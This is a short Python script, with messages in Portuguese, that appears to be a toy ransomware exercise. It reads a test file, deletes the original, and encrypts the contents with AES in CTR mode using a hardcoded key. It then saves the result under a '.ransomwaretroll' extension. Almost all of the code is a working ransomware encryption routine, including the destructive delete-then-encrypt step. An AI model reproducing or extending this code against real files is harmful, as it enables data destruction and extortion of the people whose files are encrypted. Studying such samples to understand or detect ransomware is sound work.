import os
import pyaes # type: ignore

def encrypt_file(file_name, key):
    try:
        with open(file_name, "rb") as file:
            file_data = file.read()
        
        os.remove(file_name)

        aes = pyaes.AESModeOfOperationCTR(key)
        crypto_data = aes.encrypt(file_data)
        new_file_name = file_name + ".ransomwaretroll"
        with open(new_file_name, "wb") as new_file:
            new_file.write(crypto_data)
        
        print(f"Arquivo {file_name} criptografado com sucesso para {new_file_name}")
    except FileNotFoundError:
        print(f"Erro: O arquivo {file_name} não foi encontrado.")

if __name__ == "__main__":
    KEY = b"testeransomwares" 
    encrypt_file("teste.txt", KEY)